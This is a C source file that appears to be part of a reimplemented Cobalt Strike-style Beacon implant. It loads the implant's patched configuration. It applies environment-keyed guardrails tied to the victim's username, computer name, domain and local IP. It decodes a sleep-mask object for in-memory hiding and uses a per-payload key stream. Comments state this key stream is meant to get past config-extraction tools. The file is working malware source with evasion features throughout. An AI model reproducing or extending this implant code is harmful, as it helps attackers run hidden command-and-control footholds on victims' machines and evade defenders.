/* API to retrieve and set Beacon settings */
#include <winsock2.h>
#include <ws2tcpip.h>
#include <Windows.h>
#include <stdlib.h>
#include <string.h>
#include "parse.h"
#include "beacon.h"
#include "beacon_gate.h" /* GATE_API_COUNT: how many bytes setting 78 has */
#include "track_memory.h"
#include "datastore.h"
#include "lit.h"     /* XLIT_MUL / XLIT_ADD: the step of the config block's key stream */

#pragma comment(lib, "ws2_32.lib")

#define TYPE_NONE  0
#define TYPE_SHORT 1
#define TYPE_INT   2
#define TYPE_PTR   3

typedef struct {
	unsigned short type;
	union {
		unsigned short s_value;
		unsigned int   i_value;
		char *         p_value;
	} value;
} setting;

setting * settings;
setting * guard_settings;
void    * beacon_ptr;

/* Slots of the settings table: one per official index (0..127), then one
 * per index of ours (SETTING_PRIVATE_BASE and up - the official table goes
 * on from 91, so ours sit well above it). slot_of maps an index to its slot;
 * -1 for an index that is neither. */
#define SETTINGS_SLOTS        128
#define SETTING_PRIVATE_COUNT 16
#define SETTINGS_TOTAL        (SETTINGS_SLOTS + SETTING_PRIVATE_COUNT)

static int slot_of(int field) {
	if (field >= 0 && field < SETTINGS_SLOTS)
		return field;
	if (field >= SETTING_PRIVATE_BASE && field < SETTING_PRIVATE_BASE + SETTING_PRIVATE_COUNT)
		return SETTINGS_SLOTS + (field - SETTING_PRIVATE_BASE);
	return -1;
}

/* byte length of each TYPE_PTR setting's malloc'd blob (0 = not a ptr
 * setting). Consumers walking a setting's TLVs need the real allocation
 * size - guessing a constant over-reads the heap when the setting is
 * shorter (see hostprof_reload). Indexed by slot. */
static unsigned int setting_lengths[SETTINGS_TOTAL];

/* C-58: live settings-table write (beacon_gate runtime toggle - same
 * in-place semantics as the beacon_config host hot-swap). */
void setting_apply_int(int field, int value) {
	int slot = slot_of(field);
	if (slot < 0)
		return;
	settings[slot].type = TYPE_INT;
	settings[slot].value.i_value = value;
}

unsigned int setting_length(int field) {
	int slot = slot_of(field);
	if (slot < 0)
		return 0;
	return setting_lengths[slot];
}

/* 4.9.1 TeamServer writes exactly Settings.PATCH_SIZE bytes at AAAABBBB
 * (see BeaconPayload.java / Settings.java). The template allocation is larger
 * so 4.5's 4096-byte blob still fits. Checksum and the key stream cover this
 * length. */
#define SETTINGS_BLOB_SIZE 6144
#define GUARD_BLOB_SIZE    2048

/* raw-first step 2 (2026-12-06): the block is not XOR 0x2E any more - the
 * stock encoding, the one every config ripper starts with. The last 8 bytes
 * are a seed each payload gets of its own (BeaconPayload: random bytes,
 * written before the checksum is taken); everything before them is XORed
 * with a key stream stepped once per byte from that seed, the top byte of
 * the state the key - the step lit.h uses. The team server masks the whole
 * block, seed included, so the seed is read after the guard rails come off
 * and before the stream is applied. Reference: _re/cfg_stream.py. */
#define SETTINGS_SEED_SIZE 8

static void settings_unstream(unsigned char * block, int len) {
	unsigned long long h;
	int x;

	memcpy(&h, block + len - SETTINGS_SEED_SIZE, sizeof(h));
	for (x = 0; x < len - SETTINGS_SEED_SIZE; x++) {
		h = h * XLIT_MUL + XLIT_ADD;
		block[x] = (unsigned char)(block[x] ^ (unsigned char)(h >> 56));
	}
}

#define GUARD_USER             5
#define GUARD_COMPUTER         6
#define GUARD_DOMAIN           7
#define GUARD_LOCAL_IP         8
#define GUARD_PAYLOAD_CHECKSUM 9

/* Test hook: when set, settings_init uses these instead of the live host env.
 * Call with user==NULL to clear. Production never calls this. */
static int          env_override_set;
static char         env_override_user[256];
static char         env_override_computer[256];
static char         env_override_domain[256];
static unsigned int env_override_ip_nbo;

void settings_set_env_override(const char * user, const char * computer, const char * domain, unsigned int ip_nbo) {
	if (user == NULL) {
		env_override_set = 0;
		memset(env_override_user, 0, sizeof(env_override_user));
		memset(env_override_computer, 0, sizeof(env_override_computer));
		memset(env_override_domain, 0, sizeof(env_override_domain));
		env_override_ip_nbo = 0;
		return;
	}
	env_override_set = 1;
	memset(env_override_user, 0, sizeof(env_override_user));
	memset(env_override_computer, 0, sizeof(env_override_computer));
	memset(env_override_domain, 0, sizeof(env_override_domain));
	strncpy(env_override_user, user, sizeof(env_override_user) - 1);
	if (computer != NULL)
		strncpy(env_override_computer, computer, sizeof(env_override_computer) - 1);
	if (domain != NULL)
		strncpy(env_override_domain, domain, sizeof(env_override_domain) - 1);
	env_override_ip_nbo = ip_nbo;
}

setting setting_get(int id) {
	static const setting none = { TYPE_NONE, { 0 } };
	int slot = slot_of(id);
	if (slot < 0)
		return none;
	return settings[slot];
}

/* PATCH_SIZE = sizeof(arguments) */
/* 4.9.1: TeamServer writes a 6144-byte randomized-padded blob at the AAAABBBB
 * magic (4.5 wrote 4096). Sized exactly 6144: every byte of raw .data counts
 * against the official dns stager's 2047-chunk x 255 collection cap
 * (522,240 chars) - the 2026-11-05 x86 dnsb overflowed it by 2KB of padding
 * alone and the stage truncated mid-stream. */
#define PATCH_SIZE 6144

/* patch this value with something that matches our arguments structure */
const char mystrs[4096] = "TTTTSSSSUUUUVVVVWWWWXXXXYYYYZZZZ"; /* const puts this right where we want it! */
char myargs[PATCH_SIZE] = "AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRR";

/* 4.9.1 template regions. The 4.9.1 TeamServer patches these magic placeholders
 * by file-wide string search (BeaconPayload.indexOf / replaceAt):
 *
 *   SSSSLLLLEEEEPPPPMMMMAAAASSSSKKKK -> the sleep-mask object (patchSleepMaskString
 *     has NO missing-magic guard, so payload generation hard-fails without it).
 *     Behind the 32-byte marker this source states, in decimal digits, how
 *     many bytes the TS patches here (SLEEPMASK_REGION_PATCH); a sleeve built
 *     before that has a NUL there and the TS falls back to 16384. The patch:
 *     [XOR key 4][BE object length; bit 31 = the object speaks the 4.10+
 *     sleep_mask(BEACON_INFO *, FUNCTION_CALL *) entry][object XOR key][random
 *     padding]. sleepmask_decode() is its inverse; GargleSleep runs the
 *     object. Unpatched SSSS falls back to the 4.5 trampoline.
 *
 *   GGGGuuuu...dddd -> 2048-byte BeaconGuardrails blob. applyPatch is optional
 *     on the TS (skips if magic is absent). When patched, settings_init reverses
 *     the env XOR chain and checksum before parsing. Unpatched magic = no-op.
 *
 * The 4.5 TeamServer ignores both regions, so one binary serves 4.5 and 4.9.1. */
#ifndef SLEEPMASK_REGION_PATCH
#define SLEEPMASK_REGION_PATCH 16384
#endif
#define SM_STR_(x) #x
#define SM_STR(x) SM_STR_(x)
/* the beacon's x64 sleeve publishes 65536 (beacon.vcxproj); every other
 * build keeps the original 16384 */
char sleepmask_region[48 + SLEEPMASK_REGION_PATCH] = "SSSSLLLLEEEEPPPPMMMMAAAASSSSKKKK" SM_STR(SLEEPMASK_REGION_PATCH);
char guard_region[2112] = "GGGGuuuuaaaarrrrddddRRRRaaaaiiiillllssssPPPPaaaayyyyllllooooaaaadddd";

/*
 * TS BeaconGuardrails.applyPatch does indexOf(the 68-byte marker) on the
 * whole DLL. A second identical .rdata literal (used only for memcmp) is
 * found first; the 2048-byte guard blob then overwrites .rdata, guard_region
 * stays GGGG, memcmp says "patched", checksum fail-closes, SETTING_PUBKEY
 * stays NULL, rsa_import ARGCHK-aborts before checkin. Split the compare
 * so the 68-byte needle exists only in guard_region.
 */
static int guard_region_is_unpatched(void) {
	static const char a[] = "GGGGuuuuaaaarrrrddddRRRRaaaaiiii";
	static const char b[] = "llllssssPPPPaaaayyyyllllooooaaaadddd";
	return memcmp(guard_region, a, 32) == 0 && memcmp(guard_region + 32, b, 36) == 0;
}

/* Inverse of BeaconPayload.buildSleepMaskPatch: [0:4]=XOR key (1..252),
 * [4:8]=BE object length in the clear with bit 31 marking the 4.10+ entry
 * contract, [8:]=object XOR key[i%4]. *contract410 (may be NULL) takes the
 * flag. Unpatched SSSSLLLL… returns 0 so GargleSleep uses the 4.5
 * trampoline. */
#define SLEEPMASK_CONTRACT_410 0x80000000

int sleepmask_decode(char * out, int max, int * contract410) {
	unsigned char * r = (unsigned char *)sleepmask_region;
	unsigned char key[4];
	unsigned int len;
	unsigned int i;
	if (out == NULL || max <= 0)
		return 0;
	if (r[0] == 'S' && r[1] == 'S' && r[2] == 'S' && r[3] == 'S')
		return 0;
	key[0] = r[0]; key[1] = r[1]; key[2] = r[2]; key[3] = r[3];
	memcpy(&len, r + 4, 4);
	len = ntohl(len);
	if (contract410 != NULL)
		*contract410 = (len & SLEEPMASK_CONTRACT_410) != 0;
	len &= ~SLEEPMASK_CONTRACT_410;
	if (len == 0 || len > SLEEPMASK_REGION_PATCH - 8 || (int)len > max)
		return 0;
	memcpy(out, r + 8, len);
	for (i = 0; i < len; i++)
		out[i] = (char)(out[i] ^ key[i % 4]);
	return (int)len;
}

/* Does the region hold an object for the 4.10+ entry contract? (The flag
 * without the decode.) */
int sleepmask_contract(void) {
	unsigned char * r = (unsigned char *)sleepmask_region;
	unsigned int len;
	if (r[0] == 'S' && r[1] == 'S' && r[2] == 'S' && r[3] == 'S')
		return 0;
	memcpy(&len, r + 4, 4);
	return (ntohl(len) & SLEEPMASK_CONTRACT_410) != 0;
}

unsigned short setting_short(int field) {
	setting value = setting_get(field);
	if (value.type == TYPE_SHORT)
		return value.value.s_value;

	return 0;
}

unsigned int setting_int(int field) {
	setting value = setting_get(field);
	if (value.type == TYPE_INT)
		return value.value.i_value;

	return 0;
}

void * get_beacon_ptr() {
	return beacon_ptr;
}

char * setting_ptr(int field) {
	setting value = setting_get(field);
	if (value.type == TYPE_PTR)
		return value.value.p_value;

	return NULL;
}

unsigned int setting_len(int field) {
	return strlen(setting_ptr(field));
}

/* setting 78 (stage.beacon_gate): one byte per API the profile gates, 0 or
 * 1, in the order of the sleepmask kit's WinApi enum - which is the order
 * of GATE_API_* (beacon_gate.h). As the bitmask gate_api_enabled tests. A
 * missing blob gates nothing; one longer than the API list is read up to
 * its end. */
unsigned int setting_gate_mask(void) {
	unsigned char * options = (unsigned char *)setting_ptr(SETTING_BEACON_GATE);
	unsigned int length = setting_length(SETTING_BEACON_GATE);
	unsigned int mask = 0;
	unsigned int i;

	if (options == NULL)
		return 0;
	if (length > GATE_API_COUNT)
		length = GATE_API_COUNT;
	for (i = 0; i < length; i++) {
		if (options[i] != 0)
			mask |= 1u << i;
	}
	return mask;
}

/* BeaconGuardrails.mask_forwards: data[i] ^= key[i % keylen] */
static void xor_forwards(unsigned char * data, int dlen, const unsigned char * key, int klen) {
	int i;
	if (data == NULL || key == NULL || dlen <= 0 || klen <= 0)
		return;
	for (i = 0; i < dlen; i++)
		data[i] = (unsigned char)(data[i] ^ key[i % klen]);
}

/* BeaconGuardrails.mask_backwards: data[i] ^= key[keylen-1 - i%keylen] */
static void xor_backwards(unsigned char * data, int dlen, const unsigned char * key, int klen) {
	int i;
	if (data == NULL || key == NULL || dlen <= 0 || klen <= 0)
		return;
	for (i = 0; i < dlen; i++)
		data[i] = (unsigned char)(data[i] ^ key[klen - 1 - (i % klen)]);
}

/* BeaconGuardrails.quickChecksum: Σ(byte * (i%3+1)) % 99999999 */
static unsigned int quick_checksum(const unsigned char * data, int len) {
	unsigned long sum = 0;
	int i;
	if (data == NULL || len <= 0)
		return 0;
	for (i = 0; i < len; i++)
		sum = (sum + (unsigned long)((data[i] & 0xFF) * (i % 3 + 1))) % 99999999UL;
	return (unsigned int)sum;
}

static void ascii_tolower_buf(char * s) {
	if (s == NULL)
		return;
	for (; *s != '\0'; s++) {
		if (*s >= 'A' && *s <= 'Z')
			*s = (char)(*s + 32);
	}
}

static unsigned short guard_short(int field) {
	if (guard_settings == NULL)
		return 0;
	if (guard_settings[field].type == TYPE_SHORT)
		return guard_settings[field].value.s_value;
	return 0;
}

static unsigned int guard_int(int field) {
	if (guard_settings == NULL)
		return 0;
	if (guard_settings[field].type == TYPE_INT)
		return guard_settings[field].value.i_value;
	return 0;
}

/* flag encoding from BeaconGuardrails.buildGuardSettings:
 *   1           = exact (full local name)
 *   1+keylen    = suffix wildcard (first keylen chars of local name)
 *   257+keylen  = prefix wildcard (last keylen chars of local name)
 * Returns key length; writes bytes (no NUL) into out. */
static int derive_name_key(char * out, int outmax, const char * name, unsigned short flag) {
	int nlen;
	int klen;
	if (out == NULL || outmax <= 0 || name == NULL || flag == 0)
		return 0;
	nlen = (int)strlen(name);
	if (nlen <= 0)
		return 0;
	if (flag == 1) {
		klen = nlen;
	}
	else if (flag < 257) {
		klen = (int)flag - 1;
		if (klen > nlen)
			klen = nlen;
	}
	else {
		klen = (int)flag - 257;
		if (klen > nlen)
			klen = nlen;
		name = name + (nlen - klen);
	}
	if (klen > outmax)
		klen = outmax;
	if (klen <= 0)
		return 0;
	memcpy(out, name, klen);
	return klen;
}

static void unmask_with_name(unsigned char * blob, int blen, const char * name, unsigned short flag) {
	char key[256];
	int klen;
	if (flag == 0)
		return;
	klen = derive_name_key(key, (int)sizeof(key), name, flag);
	if (klen > 0)
		xor_forwards(blob, blen, (unsigned char *)key, klen);
}

static void unmask_with_ip(unsigned char * blob, int blen, unsigned int ip_nbo, unsigned int segs) {
	unsigned char key[4];
	if (segs == 0)
		return;
	memcpy(key, &ip_nbo, 4); /* S_addr is already network-order bytes */
	if (segs > 4)
		segs = 4;
	if (segs < 4)
		memset(key + segs, 0, 4 - segs);
	xor_forwards(blob, blen, key, 4);
}

static unsigned int collect_local_ip_nbo(void) {
	WSADATA wsa;
	SOCKET sd;
	INTERFACE_INFO list[20];
	DWORD nbytes = 0;
	unsigned int ret = 0;
	int n;
	int i;

	WSAStartup(MAKEWORD(2, 2), &wsa);
	sd = WSASocket(AF_INET, SOCK_DGRAM, 0, 0, 0, 0);
	if (sd == INVALID_SOCKET)
		return 0;
	if (WSAIoctl(sd, SIO_GET_INTERFACE_LIST, 0, 0, &list, sizeof(list), &nbytes, 0, 0) == 0) {
		n = (int)(nbytes / sizeof(INTERFACE_INFO));
		for (i = 0; i < n; i++) {
			SOCKADDR_IN * addr = (SOCKADDR_IN *)&(list[i].iiAddress);
			u_long flags = list[i].iiFlags;
			if (!(flags & IFF_LOOPBACK) && (flags & IFF_UP)) {
				ret = addr->sin_addr.S_un.S_addr;
				break;
			}
		}
	}
	closesocket(sd);
	return ret;
}

static void parse_tlv_table(setting * table, int ntable, char * blob, int bloblen) {
	datap parser;
	short index;
	short type;
	short length;
	int slot;
	char * ptr;

	data_init(&parser, blob, bloblen);
	while (TRUE) {
		index = data_short(&parser);
		if (index <= 0)
			break;
		type = data_short(&parser);
		length = data_short(&parser);
		slot = slot_of(index);
		if (slot < 0 || slot >= ntable) {
			data_ptr(&parser, length);
			continue;
		}
		table[slot].type = type;
		switch (type) {
		case TYPE_SHORT:
			table[slot].value.s_value = data_short(&parser);
			break;
		case TYPE_INT:
			table[slot].value.i_value = data_int(&parser);
			break;
		case TYPE_PTR:
			ptr = data_ptr(&parser, length);
			if (ptr == NULL)
				break;
			table[slot].value.p_value = (char *)malloc(length);
			if (table[slot].value.p_value == NULL)
				break;
			setting_lengths[slot] = length;
			memcpy(table[slot].value.p_value, ptr, length);
			/* Gargle sections table is walked during XOR; masking it in
			 * heap_records encrypts the walk list before Sleep. */
			track_memory_add(table[slot].value.p_value, length, TRACK_MEMORY_MALLOC,
				index == SETTING_GARGLE_SECTIONS ? FALSE : TRUE, NULL);
			break;
		default:
			data_ptr(&parser, length);
			break;
		}
	}
}

void settings_init(void * bptr) {
	char user[256];
	char computer[256];
	char domain[256];
	unsigned int ip_nbo;
	DWORD nsize;
	int guard_patched;

	beacon_ptr = bptr;

	settings = (setting *)malloc(sizeof(setting) * SETTINGS_TOTAL);
	memset(settings, 0, sizeof(setting) * SETTINGS_TOTAL);
	track_memory_add(settings, sizeof(setting) * SETTINGS_TOTAL, TRACK_MEMORY_MALLOC, TRUE, NULL);
	memset(setting_lengths, 0, sizeof(setting_lengths));

	guard_settings = (setting *)malloc(sizeof(setting) * SETTINGS_TOTAL);
	memset(guard_settings, 0, sizeof(setting) * SETTINGS_TOTAL);
	track_memory_add(guard_settings, sizeof(setting) * SETTINGS_TOTAL, TRACK_MEMORY_MALLOC, TRUE, NULL);

	memset(user, 0, sizeof(user));
	memset(computer, 0, sizeof(computer));
	memset(domain, 0, sizeof(domain));
	ip_nbo = 0;

	if (env_override_set) {
		strncpy(user, env_override_user, sizeof(user) - 1);
		strncpy(computer, env_override_computer, sizeof(computer) - 1);
		strncpy(domain, env_override_domain, sizeof(domain) - 1);
		ip_nbo = env_override_ip_nbo;
	}
	else {
		nsize = (DWORD)sizeof(user);
		GetUserNameA(user, &nsize);
		nsize = (DWORD)sizeof(computer);
		GetComputerNameA(computer, &nsize);
		nsize = (DWORD)sizeof(domain);
		GetComputerNameExA(ComputerNameDnsDomain, domain, &nsize);
		ip_nbo = collect_local_ip_nbo();
	}
	ascii_tolower_buf(user);
	ascii_tolower_buf(computer);
	ascii_tolower_buf(domain);

	/* Unpatched template (4.5 TS, or 4.9.1 generation skipped applyPatch):
	 * the GGGG magic is still sitting in the region — skip the whole chain. */
	guard_patched = !guard_region_is_unpatched();

	if (guard_patched) {
		unsigned char guard_work[GUARD_BLOB_SIZE];

		memcpy(guard_work, guard_region, GUARD_BLOB_SIZE);
		/* buildGuardPatch: mask_backwards(mask_forwards(plain, [0x8A]), settings) */
		xor_backwards(guard_work, GUARD_BLOB_SIZE, (unsigned char *)myargs, SETTINGS_BLOB_SIZE);
		{
			unsigned char k8a = 0x8A;
			xor_forwards(guard_work, GUARD_BLOB_SIZE, &k8a, 1);
		}
		parse_tlv_table(guard_settings, SETTINGS_TOTAL, (char *)guard_work, GUARD_BLOB_SIZE);
		memset(guard_work, 0, sizeof(guard_work));

	/* Reverse of BeaconPayload hashWithUsername/Computer/Domain/LocalIP
	 * (those run after the key stream, so unmask BEFORE it). */
	unmask_with_ip((unsigned char *)myargs, SETTINGS_BLOB_SIZE, ip_nbo, guard_int(GUARD_LOCAL_IP));
	unmask_with_name((unsigned char *)myargs, SETTINGS_BLOB_SIZE, domain, guard_short(GUARD_DOMAIN));
	unmask_with_name((unsigned char *)myargs, SETTINGS_BLOB_SIZE, computer, guard_short(GUARD_COMPUTER));
	unmask_with_name((unsigned char *)myargs, SETTINGS_BLOB_SIZE, user, guard_short(GUARD_USER));
	}

	settings_unstream((unsigned char *)myargs, SETTINGS_BLOB_SIZE);

	if (guard_patched && guard_int(GUARD_PAYLOAD_CHECKSUM) != 0) {
		unsigned int expect = guard_int(GUARD_PAYLOAD_CHECKSUM) - 1;
		unsigned int got = quick_checksum((unsigned char *)myargs, SETTINGS_BLOB_SIZE);
		if (got != expect) {
			/* Fail closed: leave the settings table empty so the beacon cannot
			 * talk. Matches official "checksum pass → parse entries". */
			memset(myargs, 0, PATCH_SIZE);
			return;
		}
	}

	parse_tlv_table(settings, SETTINGS_TOTAL, myargs, SETTINGS_BLOB_SIZE);
	memset(myargs, 0, PATCH_SIZE);
	cs49_apply_settings();
}
